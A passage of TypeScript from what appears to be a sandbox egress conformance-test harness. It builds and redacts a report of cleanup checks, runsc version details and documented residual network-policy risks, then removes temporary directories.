          unauthorizedMockHits: mainUnauthorizedHits,
        },
        cleanup: {
          socketRemoved:
            !fs.existsSync(mainSockPath) &&
            !fs.existsSync(rebindSockPath) &&
            !fs.existsSync(plainSockPath),
          scratchRemoved:
            mainExec.cleanup.scratchRemoved &&
            rebindExec.cleanup.scratchRemoved &&
            plainExec.cleanup.scratchRemoved,
          containersRemaining:
            mainExec.cleanup.containersRemaining +
            rebindExec.cleanup.containersRemaining +
            plainExec.cleanup.containersRemaining,
          lingeringPids:
            mainExec.cleanup.lingeringPids +
            rebindExec.cleanup.lingeringPids +
            plainExec.cleanup.lingeringPids,
        },
      });
    }

    const rawReport: S5ConformanceReport = {
      schemaVersion: S5_SCHEMA_VERSION,
      generatedAtUtc: new Date().toISOString(),
      runId,
      hostKernel: os.release(),
      runscReleaseTag: verifiedRunscTag,
      runscBinarySha256: verifiedRunscSha,
      expectedProbeFloor: S5_EXPECTED_PROBE_FLOOR,
      hostControls,
      substrates: substrateReports,
      architectureMatrixCount: 5,
      residuals: [
        "Tier-2 opt-in transparent tunneling enforces strict pre-dial CONNECT === ClientHello SNI and post-DNS v4/v6 deny-CIDRs but does not inspect inner HTTP Host headers on shared multi-tenant CDNs (Tier-1 hosts are strictly banned from Tier-2).",
        "Allowed-domain own-data exfiltration over permitted Tier-1 endpoints (allowed GitHub repo and api.anthropic.com /v1/messages) remains an accepted ADR-355 Threat T4 residual.",
        "Host-side cron-egress-nftables.sh operates in IPv4-only table ip filter; IPv6 deny enforcement relies on the S5 Host UDS Egress Policy Proxy (and Squid on the gateway).",
      ],
    };

    const report = redactS5Report(rawReport);
    const evaluation = evaluateS5Results(report, { requiredSubstrates });
    return { report, evaluation };
  } finally {
    await decoyStack.close();
    await upstreams.close();
    try {
      fs.rmSync(workDir, { recursive: true, force: true });
    } catch {
      /* best-effort cleanup */
    }
    try {
      fs.rmSync(sockDir, { recursive: true, force: true });
    } catch {
      /* best-effort cleanup */
    }
  }
}
